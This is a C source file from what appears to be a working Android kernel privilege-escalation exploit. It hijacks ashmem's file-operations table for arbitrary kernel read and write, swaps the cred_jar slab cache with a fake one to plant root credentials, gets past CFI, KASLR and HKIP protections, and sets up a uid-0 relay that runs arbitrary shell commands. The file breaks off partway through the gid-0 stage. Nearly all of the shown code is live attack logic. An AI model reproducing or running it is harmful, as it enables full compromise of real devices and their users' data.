/*
 * fops — CFI helpers + try_cfi_stage cred/fk3/rootsvc orchestration.
 * Layer: orchestration.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#include "common.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#include "relay.h"
#include "hvc_rw.h"
#include "selinux_spoof.h"

#define PSELECT_CFI_ROUTE_ATTEMPTS 24

/*
 * The in-process pselect route
 */

atomic_int cfi_stage_done;
atomic_int exploit_abort;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
/* Set when a failed CFI stage could not put ashmem_misc.fops back.  A later
 * attempt in the same boot would then open /dev/ashmem with f_op == NULL and
 * any close() of that fd dies in filp_close -> CFI failure -> blackbox reboot
 * (pstore 127s, target 0x30).  The supervisor must not retry in that state. */
int cfi_restore_failed;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;
int g_exp64_pid; /* set by api.c on child completion */

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  errno = 0;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  int wr_errno = errno;
  errno = 0;
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  int rd_errno = errno;
  int ok =
      wr == (ssize_t)sizeof(llseek) && rd == (ssize_t)sizeof(after) && after == llseek;
  pr_info("cfi repair llseek ok=%d wr=%zd(%d) rd=%zd(%d) after=%016llx "
          "want=%016llx\n",
          ok, wr, wr_errno, rd, rd_errno, (unsigned long long)after,
          (unsigned long long)llseek);
  return ok;
}

int restore_slide_boot_id(int fd) {
  /* random_table[4].data == sysctl_bootid (verified in the image at
   * 0xffffffc013acb880 / 0x3e39cdc); writing the canonical value back is a
   * no-op that doubles as an "arbitrary read/write works" check. */
  /* NB: SLIDE_*_DATA / SLIDE_SYSCTL_BOOTID are P0_DATA_ALIAS forms (linear
   * map, phys-load based).  canon_addr() expects a *link-time image* address,
   * so use the *_IMAGE variants — passing the alias yields garbage like
   * 0xffffff973e14b880 and the read faults the kernel. */
  uintptr_t boot_id_data = canon_addr(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE);
  slide_bootid_want = canon_addr(SLIDE_SYSCTL_BOOTID_IMAGE);
  if (getenv("CFI_SKIP_BOOTID")) {
    pr_warning("cfi skip-bootid set\n");
    return 1;
  }
  pr_info("bootid: read %016zx\n", boot_id_data);
  ssize_t r0 = configfs_read_once(fd, boot_id_data, &slide_bootid_before,
                                  sizeof(slide_bootid_before));
  pr_info("bootid: read ret=%zd before=%016llx errno=%d\n", r0,
          (unsigned long long)slide_bootid_before, errno);
  pr_info("bootid: write %016zx <- %016llx\n", boot_id_data,
          (unsigned long long)slide_bootid_want);
  slide_bootid_restore_ret = configfs_write_once(fd, boot_id_data, &slide_bootid_want,
                                                 sizeof(slide_bootid_want));
  pr_info("bootid: write ret=%zd errno=%d\n", slide_bootid_restore_ret, errno);
  configfs_read_once(fd, boot_id_data, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret, (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want, (unsigned long long)slide_bootid_after,
          errno);
  int boot_id_restored = slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
                         slide_bootid_after == slide_bootid_want;

#ifdef SLIDE_RB_PARENT_TYPE_RESTORE
  uintptr_t parent_type = canon_addr(SLIDE_LOGGERS_0_1_IMAGE) + sizeof(uint64_t);
  uint64_t type_before = 0;
  uint64_t type_after = 0;
  uint64_t type_want = SLIDE_RB_PARENT_TYPE_RESTORE;
  configfs_read_once(fd, parent_type, &type_before, sizeof(type_before));
  ssize_t type_restore_ret =
      configfs_write_once(fd, parent_type, &type_want, sizeof(type_want));
  configfs_read_once(fd, parent_type, &type_after, sizeof(type_after));
  pr_info("slide restore rb parent type pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), type_restore_ret, (unsigned long long)type_before,
          (unsigned long long)type_want, (unsigned long long)type_after, errno);
  return boot_id_restored && type_restore_ret == (ssize_t)sizeof(type_want) &&
         type_after == type_want;
#else
  return boot_id_restored;
#endif
}

static void gid0_dbg(const char *fmt, ...);

/* Two-phase cred_jar takeover, split across processes because the worker's
 * SVC_SID (init) domain is denied the ashmem ioctl the configfs primitive
 * needs:
 *   parent: gid0_arm_fake_jar()  -> cred_jar points at our fake cache
 *   worker: setresuid(0)         -> prepare_creds() hands out fobj
 *   parent: gid0_finish_fake_jar() -> fobj->security = inherited blob, restore
 *   worker: setresuid(0)         -> live cred with the inherited domain
 * With unchanged ids neither syscall needs a capability, and both commits run
 * hkip_update_xid_root() on creds whose uid/gid bits are already set. */
/* Two-phase cred_jar takeover.  NOTE: the fake cache's cpu_slab is only valid
 * on CORE, so the global cred_jar must be restored ASAP after the worker's
 * commit -- any other CPU allocating a cred inside the window walks a bogus
 * per-cpu slab (kmem_cache_alloc freelist poison).  A per-cpu-freelist hijack
 * would remove the race, but it requires READING the real cred_jar's internals
 * (cpu_slab/offset/random), which HARDENED_USERCOPY forbids via the configfs
 * read path (usercopy_abort on the 'kmem_cache' slab object, pstore 211s).
 * So we keep the fake-jar swap and keep the window as tight as possible. */
static int gid0_arm_fake_jar(int fd, uint64_t *real_jar_out) {
  /* Must run on the same CPU the worker is pinned to (CORE): the fake cache's
   * cpu_slab is `fake_cpu_slab - __per_cpu_offset[cpu]`. */
  cpu_set_t acs;
  CPU_ZERO(&acs);
  CPU_SET(CORE, &acs);
  sched_setaffinity(0, sizeof(acs), &acs);
  unsigned cpu = 0;
  syscall(SYS_getcpu, &cpu, NULL, NULL);
  uint64_t poff = 0;
  configfs_read_once(fd, canon_addr(PER_CPU_OFFSET) + cpu * 8, &poff, sizeof(poff));
  uint64_t real_jar = 0;
  if (configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar)) !=
      8) {
    return 0;
  }
  uintptr_t fcache = page_base + 0x2000;
  uintptr_t fcpu = page_base + 0x2100;
  uintptr_t fobj = page_base + 0x2200;
  unsigned char cb[0x100];
  memset(cb, 0, sizeof(cb));
  put64(cb, 0x00, (uint64_t)(fcpu - (uintptr_t)poff));
  put32(cb, 0x1c, 0xa8);
  for (size_t o = 0; o < sizeof(cb); o += 0x38) {
    size_t n = sizeof(cb) - o;
    if (n > 0x38) {
      n = 0x38;
    }
    configfs_write_once(fd, fcache + o, cb + o, n);
  }
  unsigned char ub[0x18];
  memset(ub, 0, sizeof(ub));
  put64(ub, 0x00, fobj);
  put64(ub, 0x10, fcpu);
  configfs_write_once(fd, fcpu, ub, sizeof(ub));
  uint64_t enc = __builtin_bswap64((uint64_t)fobj);
  configfs_write_once(fd, fobj, &enc, sizeof(enc));
  uint64_t fj = fcache;
  if (configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &fj, sizeof(fj)) != 8) {
    uint64_t rj = real_jar;
    configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
    return 0;
  }
  *real_jar_out = real_jar;
  return 1;
}

static void gid0_finish_fake_jar(int fd, uint64_t real_jar, uintptr_t target_sec,
                                 uintptr_t fobj) {
  if (target_sec && (target_sec >> 48) == 0xffffULL) {
    configfs_write_once(fd, fobj + CRED_SECURITY_OFF, &target_sec, sizeof(target_sec));
  }
  uint64_t rj = real_jar;
  configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
}

static void gid0_dbg(const char *fmt, ...) {
  int f = open("/dev/.hagisk_dev/gid0.dbg", O_WRONLY | O_CREAT | O_APPEND, 0666);
  if (f < 0) {
    return;
  }
  char b[256];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(b, sizeof(b), fmt, ap);
  va_end(ap);
  if (n > 0) {
    ssize_t w = write(f, b, (size_t)n);
    (void)w;
  }
  close(f);
}

/* Post-exploit PI cleanup: the waiter thread's task->pi_blocked_on still
 * references the consumed fake waiter on its frozen kernel stack.  A later
 * PI chain walk that reaches it re-enters our stale tree and oopses
 * (rt_mutex_adjust_prio_chain+0x1f8 ldar [x25], x25=[pi_state+0x38]=NULL,
 * victim = exp64 thread, pstore 389s).  Null the pointer through the
 * physical (hvc) path -- task_struct via copy_*_user trips HARDENED_USERCOPY.
 * Locate: leader task by pid via init_task.tasks@0x538/pid@0x640; thread
 * circle via thread_node (offset derived by matching tgid+comm); pi_blocked_on
 * by the stamped-waiter signature waiter+0x30 == fake_task (page_base+0x2380,
 * stack.c efds+16). */
static void hvc3_pi_cleanup(int fd, uintptr_t page_base, int child) {
  if (child <= 0)
    return;
  struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
  uintptr_t ft = page_base + 0x2380;
  uintptr_t it = canon_addr(SLIDE_INIT_TASK_IMAGE);
  uintptr_t L = 0;
  uint64_t nx = 0;
  if (hvc_read_at(&h, it + TS_TASKS_OFF, &nx, 8) != 0)
    return;
  for (int g = 0; g < 8192 && nx && nx != it + TS_TASKS_OFF; g++) {
    uintptr_t t = (uintptr_t)nx - 0x538;
    uint32_t pid = 0;
    if (hvc_read_at(&h, t + TS_PID_OFF, &pid, 4) != 0)
      break;
    if ((int)pid == child) {
      L = t;
      break;
    }
    if (hvc_read_at(&h, (uintptr_t)nx, &nx, 8) != 0)
      break;
  }
  if (!L) {
    pr_warning("pi_clean: leader pid=%d not found\n", child);
    return;
  }
  int tn = -1;
  for (int off = 0x540; off < 0x7f0; off += 8) {
    uint64_t e = 0;
    uint32_t tgid = 0;
    char cm[16];
    if (hvc_read_at(&h, L + off, &e, 8) != 0 || !e || e == L + (uint64_t)off)
      continue;
    uintptr_t T = (uintptr_t)e - off;
    if (hvc_read_at(&h, T + TS_TGID_OFF, &tgid, 4) != 0 || (int)tgid != child)
      continue;
    memset(cm, 0, sizeof(cm));
    if (hvc_read_at(&h, T + TS_COMM_OFF, cm, 15) != 0)
      continue;
    if (strncmp(cm, "cve-exp64", 9) == 0) {
      tn = off;
      break;
    }
  }
  if (tn < 0) {
    pr_warning("pi_clean: thread_node offset not found\n");
    return;
  }
  int nulled = 0;
  uint64_t e = 0;
  if (hvc_read_at(&h, L + tn, &e, 8) != 0)
    return;
  for (int g = 0; g < 64 && e && (uintptr_t)(e - tn) != L; g++) {
    uintptr_t T = (uintptr_t)e - tn;
    /* Fast path: task_struct->pi_blocked_on is known to sit at +0x900 on
     * this build.  Only fall back to the blind window when that slot does
     * not hold our stamped waiter (saves ~120 hvc reads per task). */
    uint64_t P = 0, tk = 0;
    if (hvc_read_at(&h, T + TS_PI_BLOCKED_ON_OFF, &P, 8) == 0 &&
        P >= 0xffffff8000000000ULL && P < 0xffffffc000000000ULL &&
        hvc_read_at(&h, (uintptr_t)P + FAKE_WAITER_TASK_OFF, &tk, 8) == 0 && tk == ft) {
      uint64_t zero = 0;
      if (hvc_write_at(&h, T + TS_PI_BLOCKED_ON_OFF, &zero, 8) == 0) {
        uint64_t chk = 1;
        hvc_read_at(&h, T + TS_PI_BLOCKED_ON_OFF, &chk, 8);
        if (!chk) {
          pr_success("pi_clean: task %016llx pi_blocked_on@+0x%x nulled\n",
                     (unsigned long long)T, 0x900);
          nulled++;
        }
      }
      if (hvc_read_at(&h, (uintptr_t)e, &e, 8) != 0)
        break;
      continue;
    }
    for (int po = 0x818; po < 0xD00; po += 8) {
      uint64_t P = 0, tk = 0;
      if (po == 0x900) /* already probed above */
        continue;
      if (hvc_read_at(&h, T + po, &P, 8) != 0)
        break;
      if (P < 0xffffff8000000000ULL || P >= 0xffffffc000000000ULL)
        continue;
      if (hvc_read_at(&h, (uintptr_t)P + FAKE_WAITER_TASK_OFF, &tk, 8) != 0)
        continue;
      if (tk == ft) {
        uint64_t zero = 0;
        if (hvc_write_at(&h, T + po, &zero, 8) == 0) {
          uint64_t chk = 1;
          hvc_read_at(&h, T + po, &chk, 8);
          if (!chk) {
            pr_success("pi_clean: task %016llx pi_blocked_on@+0x%x nulled\n",
                       (unsigned long long)T, po);
            nulled++;
          }
        }
        break;
      }
    }
    if (hvc_read_at(&h, (uintptr_t)e, &e, 8) != 0)
      break;
  }
  pr_info("pi_clean: done nulled=%d\n", nulled);
}

/* ANA-AN00: identify the gid0 worker's LIVE cred object.  getuid()/getgid()
 * only prove which ids the cred maps to through current_user_ns(), not which
 * object it is.  This walks init_task.tasks the same way hvc3_pi_cleanup()
 * does and reads task->cred (TS_CRED_OFF); it deliberately does NOT touch the
 * cred object itself -- a previous probe that also read cred internals took
 * the device down, and slab reads through the configfs primitive are only
 * safe within the object the access starts in. */
static void ana_dump_worker_task_cred(int fd, int pid, uintptr_t fobj) {
  struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
  uintptr_t it = canon_addr(SLIDE_INIT_TASK_IMAGE);
  uint64_t nx = 0;
  if (hvc_read_at(&h, it + TS_TASKS_OFF, &nx, 8) != 0) {
    pr_warning("ana: tasks head read failed\n");
    return;
  }
  for (int g = 0; g < 8192 && nx && nx != it + TS_TASKS_OFF; g++) {
    uintptr_t t = (uintptr_t)nx - TS_TASKS_OFF;
    uint32_t tp = 0;
    if (hvc_read_at(&h, t + TS_PID_OFF, &tp, 4) != 0)
      break;
    if ((int)tp == pid) {
      uint64_t cr = 0;
      if (hvc_read_at(&h, t + TS_CRED_OFF, &cr, 8) != 0) {
        pr_warning("ana: worker cred pointer read failed\n");
        return;
      }
      pr_info("ana: worker pid=%d task=%016zx cred=%016llx fobj=%016zx match=%d\n",
              pid, (size_t)t, (unsigned long long)cr, (size_t)fobj,
              (cr == (uint64_t)fobj) ? 1 : 0);
      fsync(1);
      return;
    }
    if (hvc_read_at(&h, (uintptr_t)nx, &nx, 8) != 0)
      break;
  }
  pr_warning("ana: worker pid=%d not in task list\n", pid);
}

int try_cfi_stage(void) {
  cfi_attempts++;
  if (!kaslr_done) {
    /* Without the runtime image base every write target is a guess; a wrong
     * 8-byte write into .data can wedge the device. */
    cfi_last_step = 12;
    cfi_last_errno = 0;
    return 0;
  }
  int fd = open_ashmem_device();
  int dirty = 0;
  int can_read_back = 0;
  /* pread==0 is real-ashmem read_iter EOF: misc.fops was NEVER hijacked, so
   * there is nothing to restore and the boot is safe to retry.  Only a
   * hijacked-but-wrong table (ret>0 mismatch / ret<0) needs restore+poison. */
  int not_hijacked = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    return 0;
  }

  uintptr_t misc_fops = canon_addr(ASHMEM_MISC_FOPS);
  uint64_t pre_fops = 0;
  ssize_t pre_rb = configfs_read_once(fd, misc_fops, &pre_fops, sizeof(pre_fops));
  if (pre_rb != (ssize_t)sizeof(pre_fops) || pre_fops != fake_fops) {
    pr_warning("cfi misc_fops mismatch ret=%zd target=%016zx "
               "read=%016llx want=%016zx errno=%d\n",
               pre_rb, misc_fops, (unsigned long long)pre_fops, fake_fops, errno);
    fops_before = pre_fops;
    /* ANA-AN00: this build's real ashmem file has no .read (only .read_iter),
     * so pread() on an un-hijacked fd fails with ENOTTY instead of the EOF(0)
     * that WLZ reports.  Both mean "misc.fops was never hijacked" -> nothing to
     * restore, safe to retry in the same boot (OPTIMIZATION.md §7). */
    not_hijacked = (pre_rb == 0) || (pre_rb < 0 && (errno == ENOTTY || errno == EINVAL));
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  ssize_t n = configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  cfi_write_ret = n;
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  dirty = 1;
  cfi_dirty_seen = 1;

  /* exp64 rb-write collateral: fake_fops.llseek (+0x08, the "parent" rb
   * node's rb_right during the one-child erase) now holds the write target
   * address, so a lseek() on an ashmem fd would branch into .data.  Repair it
   * through the intact .write slot.  Best-effort only: the read-back can fail
   * on kernels where the forged configfs_buffer layout differs, and the real
   * verification of both primitives is the CFI read below. */
  if (!repair_fake_fops_llseek(fd)) {
    pr_warning("cfi llseek repair incomplete (continuing)\n");
    cfi_last_step = 2;
    cfi_last_errno = errno;
  }

  can_read_back = 1;

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r = configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  cfi_read_ret = r;
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) || memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t original_fops = canon_addr(ASHMEM_FOPS);
  pr_info("cfi step: restore misc_fops=%016zx <- %016llx\n", misc_fops,
          (unsigned long long)original_fops);
  ssize_t restore =
      configfs_write_once(fd, misc_fops, &original_fops, sizeof(original_fops));
  pr_info("cfi step: restore done ret=%zd errno=%d\n", restore, errno);
  cfi_restore_ret = restore;
  if (restore != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t before = 0;
  ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
  fops_before = before;
  if (rb != (ssize_t)sizeof(before) || before != original_fops) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  pr_info("cfi step: slide boot_id restore\n");
  if (!restore_slide_boot_id(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!kaslr_done) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }

  /* Live verification of init_task and task_struct offsets from bootunpack */
  {
    uintptr_t it = canon_addr(INIT_TASK);
    char comm[16];
    memset(comm, 0, sizeof(comm));
    configfs_read_once(fd, it + TS_COMM_OFF, comm, sizeof(comm) - 1);

    uint32_t pid_tgid[2] = {0xdead, 0xdead};
    configfs_read_once(fd, it + TS_PID_OFF, pid_tgid, sizeof(pid_tgid));

    uint64_t creds[2] = {0, 0};
    configfs_read_once(fd, it + TS_REAL_CRED_OFF, creds, sizeof(creds));

    uint64_t tasks_ptrs[2] = {0, 0};
    configfs_read_once(fd, it + TS_TASKS_OFF, tasks_ptrs, sizeof(tasks_ptrs));

    pr_success("[ADB_VERIFY] init_task @ %016zx: comm=\"%s\" pid=%u tgid=%u\n", it, comm,
               pid_tgid[0], pid_tgid[1]);
    pr_success(
        "[ADB_VERIFY] real_cred=%016llx cred=%016llx (expected init_cred=%016zx)\n",
        (unsigned long long)creds[0], (unsigned long long)creds[1],
        canon_addr(INIT_CRED));
    pr_success("[ADB_VERIFY] tasks.next=%016llx tasks.prev=%016llx "
               "(self_init_task+0x538=%016zx)\n",
               (unsigned long long)tasks_ptrs[0], (unsigned long long)tasks_ptrs[1],
               it + TS_TASKS_OFF);
  }

  /* DIAG_READ: live-verify the usercopy switches and cred_jar geometry using
   * the still-hijacked ashmem fd (misc_fops already restored, so exiting here
   * leaves no dangling fops).  Stops before any cred takeover / hvc / pipe. */
  if (getenv("DIAG_READ")) {
    uintptr_t fb = canon_addr(KIMAGE_TEXT_BASE + 0x26204ccULL);
    uintptr_t pw = canon_addr(KIMAGE_TEXT_BASE + 0x3482de4ULL);
    /* NB: bypass_usercopy_checks (+0x126206b8) is __ro_after_init/PRMEM and
     * NOT readable via configfs (translation fault); do not touch it here. */
    uintptr_t ms = canon_addr(KIMAGE_TEXT_BASE + 0x2620378ULL);
    uintptr_t vb = canon_addr(KIMAGE_TEXT_BASE + 0x3c7e810ULL);
    uintptr_t cj = canon_addr(KIMAGE_TEXT_BASE + 0x3c846d0ULL);
    uintptr_t pc = canon_addr(KIMAGE_TEXT_BASE + 0x34835f0ULL);
    uint32_t fb_v = 0, pw_v = 0;
    uint64_t ms_v = 0, vb_v = 0, jar = 0;
    configfs_read_once(fd, fb, &fb_v, 4);
    configfs_read_once(fd, pw, &pw_v, 4);
    configfs_read_once(fd, ms, &ms_v, 8);
    configfs_read_once(fd, vb, &vb_v, 8);
    configfs_read_once(fd, cj, &jar, 8);
    pr_success("[DIAG] usercopy_fallback=%u panic_on_warn=%u "
               "memstart=%016llx vabits=%llu cred_jar=%016llx\n",
               fb_v, pw_v, (unsigned long long)ms_v, (unsigned long long)vb_v,
               (unsigned long long)jar);
    uint64_t poff[8] = {0};
    configfs_read_once(fd, pc, poff, sizeof(poff));
    for (int i = 0; i < 8; i++)
      pr_success("[DIAG] per_cpu_offset[%d]=%016llx\n", i, (unsigned long long)poff[i]);
    /* DIAG_PIPE (pipe-write whitelist / per-CPU freelist) was tried and
     * REMOVED: establishing pipe phys-r/w requires reading struct page /
     * vmemmap through configfs, which faults on WLZ.  Not viable here. */
    pr_success("[DIAG] done; exiting before cred takeover\n");
    fflush(stdout);
    _exit(0);
  }

  /* FAKEFORK3: enroll the worker's own HKIP bit through the legitimate
   * unshare(CLONE_NEWUSER) commit path, while hijacking cred_jar so that
   * commit installs a cred at our known VA (fobj).  The parent then patches
   * fobj back to init_user_ns + uid 0, and the worker forks the executor.
   *
   * Why: hkip_set_bit() BUGs when the EL2 HVC refuses; the HVC for a *child*
   * pid during fork appears to be refused while the caller's own bit is still
   * false.  unshare's commit_creds() sets cap_permitted=CAP_FULL_SET and
   * calls hkip_update_xid_root() on the CURRENT pid, which is the same
   * operation that `toybox unshare -U` performs successfully on this device.
   */
  const char *env_fk3 = getenv("FAKEFORK3");
  int run_fk3 = (!env_fk3 || strcmp(env_fk3, "0") != 0);
  if (run_fk3) {
    setvbuf(stdout, NULL, _IONBF, 0);
    pr_info("rootsvc: stage enter\n");
    const char *env_svc = getenv("ROOTSVC");
    int svc_mode = (!env_svc || strcmp(env_svc, "0") != 0);
    struct sid_probe_shm {
      volatile uint32_t go;
      volatile uint32_t svc_go;
      volatile uint32_t relay_ready;
      /* Set by the parent once policydb->permissive_map carries the init
       * domain's bit: from then on the init-domain relay may read the
       * shell_data_file su.cmd channel and execve /system/bin/sh for real. */
      volatile uint32_t perm_ok;
      /* Parent stashes the inherited security blob here
       * (user memory, so it never depends on the kernel-page primitive), the
       * worker reports its setresgid/recommit outcome back for the log. */
      volatile uint64_t gid0_orig_sec;
      volatile uint32_t gid0_stage;
      volatile int32_t gid0_sg;
      volatile int32_t gid0_gr;
      volatile int32_t gid0_rs;
      volatile uint32_t gid0_uid;
      volatile uint32_t gid0_gid;
      /* Two-phase cred_jar hand-off (parent drives configfs, worker syscalls). */
      volatile uint32_t gid_r1;
      volatile uint32_t gid_r1_done;
      volatile uint32_t gid_r2;
      volatile uint32_t gid_r2_done;
      volatile uint32_t cmd_seq;
      volatile uint32_t out_done;
      volatile uint32_t out_len;
      volatile int32_t exit_status;
      /* ANA-AN00 identity probe: the parent pokes fobj->uid to a distinctive
       * value before releasing svc_go; the worker reports the uid it resolves
       * just before setresgid.  Equal => the worker's live cred really is fobj;
       * unchanged => it is a different object. */
      volatile uint32_t dbg_pre_uid;
      volatile uint32_t dbg_pre_gid;
      /* ANA-AN00: resuid/resgid as resolved through current_user_ns() right
       * before the gid change, plus the per-field setresgid() outcomes. */
      volatile uint32_t dbg_res[6];
      volatile int32_t dbg_sg3[3];
      volatile char cmd[512];
      volatile unsigned char out[2048];
      /* worker -> shell relay file bridge (for block-device reads that the
       * privileged worker can open but whose destination label it cannot
       * write, e.g. /data/local/tmp).  blob_off == 0xffffffff opens/truncates
       * blob_name, 0xfffffffd closes; otherwise pwrite(blob_off). */
      volatile uint32_t blob_req;
      volatile uint32_t blob_done;
      volatile uint32_t blob_off;
      volatile uint32_t blob_len;
      volatile int32_t blob_err;
      volatile char blob_name[128];
      volatile unsigned char blob_data[2048];
      /* worker -> shell relay command runner: arbitrary shell lines run in the
       * relay (uid 0, u:r:shell:s0) because the init worker cannot exec
       * /system/bin/sh. */
      volatile uint32_t run_req;
      volatile uint32_t run_done;
      volatile int32_t run_rc;
      volatile uint32_t run_len;
      volatile char run_cmd[512];
      volatile unsigned char run_out[2048];
    };
    struct sid_probe_shm *pshm = NULL;
    if (svc_mode) {
      pshm = mmap(NULL, 16384, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
      if (pshm == MAP_FAILED) {
        pshm = NULL;
      } else {
        memset((void *)pshm, 0, sizeof(*pshm));
      }
      signal(SIGPIPE, SIG_IGN);
    }
    struct fk3_ready {
      uint32_t stage;
      int32_t pid;
      int32_t ur_ret;
      int32_t ur_errno;
    };
    int pw[2] = {-1, -1};
    int pg[2] = {-1, -1};
    if (pipe(pw) != 0 || pipe(pg) != 0) {
      pw[0] = pw[1] = pg[0] = pg[1] = -1;
    }
    errno = 0;
    pid_t w = fork();
    int fork_errno = errno;
    if (w == 0) {
      if (pw[0] >= 0) {
        close(pw[0]);
      }
      if (pg[1] >= 0) {
        close(pg[1]);
      }
      /* Pin to the same CPU the parent uses: the fake kmem_cache's cpu_slab
       * is a per-cpu pointer computed from *this* cpu's __per_cpu_offset, so a
       * mismatch makes kmem_cache_alloc() walk a bogus slab and panic. */
      cpu_set_t s0;
      CPU_ZERO(&s0);
      CPU_SET(CORE, &s0);
      sched_setaffinity(0, sizeof(s0), &s0);
      unsigned c0 = (unsigned)CORE;
      syscall(SYS_getcpu, &c0, NULL, NULL);

      uint64_t poff = 0;
      configfs_read_once(fd, canon_addr(PER_CPU_OFFSET) + c0 * 8, &poff, sizeof(poff));
      uint64_t real_jar = 0;
      ssize_t jr =
          configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar));
      uintptr_t fcache = page_base + 0x2000;
      uintptr_t fcpu = page_base + 0x2100;
      uintptr_t fobj = page_base + 0x2200;
      pr_info("fk3: worker=%d poff=%016llx real_jar=%016llx jr=%zd fobj=%016zx\n",
              (int)getpid(), (unsigned long long)poff, (unsigned long long)real_jar, jr,
              fobj);
      fsync(1);

      long ur = -1;
      int ue = 0;
      if (jr == 8 && (real_jar >> 48) == 0xffffULL) {
        unsigned char cb[0x100];
        memset(cb, 0, sizeof(cb));
        put64(cb, 0x00, (uint64_t)(fcpu - (uintptr_t)poff));
        put32(cb, 0x1c, 0xa8);
        for (size_t o = 0; o < sizeof(cb); o += 0x38) {
          size_t n = sizeof(cb) - o;
          if (n > 0x38) {
            n = 0x38;
          }
          configfs_write_once(fd, fcache + o, cb + o, n);
        }
        unsigned char ub[0x18];
        memset(ub, 0, sizeof(ub));
        put64(ub, 0x00, fobj);
        put64(ub, 0x10, fcpu);
        configfs_write_once(fd, fcpu, ub, sizeof(ub));
        uint64_t enc = __builtin_bswap64((uint64_t)fobj);
        configfs_write_once(fd, fobj, &enc, sizeof(enc));
        uint64_t fake_jar = fcache;
        /* CRITICAL: no syscall/log/fsync between the swap and the restore.
         * A foreign thread allocating a cred (hwid.core) inside this window
         * walks the fake cpu_slab from another CPU -> freelist poison ->
         * kmem_cache_alloc Oops.  Keep the window minimal. */
        ssize_t sw = configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &fake_jar,
                                         sizeof(fake_jar));
        errno = 0;
        ur = syscall(SYS_unshare, 0x10000000 /* CLONE_NEWUSER */);
        ue = errno;
        configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar));
        pr_info("fk3: fake jar swap=%zd unshare=%ld errno=%d uid=%u "
                "(real_jar restored)\n",
                sw, ur, ue, getuid());
        fsync(1);
      }

      struct fk3_ready rr;
      memset(&rr, 0, sizeof(rr));
      rr.stage = 1;
      rr.pid = (int32_t)getpid();
      rr.ur_ret = (int32_t)ur;
      rr.ur_errno = ue;
      if (pw[1] >= 0) {
        ssize_t rw = write(pw[1], &rr, sizeof(rr));
        (void)rw;
      }
      char go = 'G';
      if (svc_mode && pshm) {
        /* Wait until the parent has installed the uid-0 cred into fobj.
         * Forking the relay earlier makes it inherit a private copy of the
         * pre-patch cred (uid 65534) — that is why whoami used to report
         * overflowuid. */
        while (!pshm->go) {
          usleep(1000);
        }
        /* Fork the shell-SID relay first so the unprivileged channel survives
         * whatever the gid probe below does. */
        pr_info("fk3: worker go uid=%u gid=%u, forking relay\n", getuid(), getgid());
        fsync(1);
        {
          /* Real gid-0 root through the *legitimate* HKIP update path.
           *
           * HKIP only rejects checks when the per-pid bit is clear, and
           * commit_creds() calls hkip_update_xid_root(), which programs that
           * bit through HVC (critdata.c:140-156).  The EL2 handler has no
           * caller-privilege check, as every kernel thread being born with
           * gid 0 proves.  Our uid bit was already set by the FakeFork3
           * unshare commit and hkip_check_xid_root() short-circuits on uid,
           * so one setresgid(0) inside the SVC_SID window flips the gid bit.
           *
           * We then put the original (shell) security pointer back so the
           * relay can still exec /system/bin/sh, and commit once more
           * (setresuid(0) with unchanged ids needs no capability) so the
           * relay inherits uid=0 gid=0 with the gid bit already set.  No
           * ROP chain and no struct-page primitive are involved. */
          for (int t = 0; t < 1000 && pshm && !pshm->svc_go; t++) {
            usleep(5000);
          }
          uint64_t orig_sec = 0;
          if (pshm) {
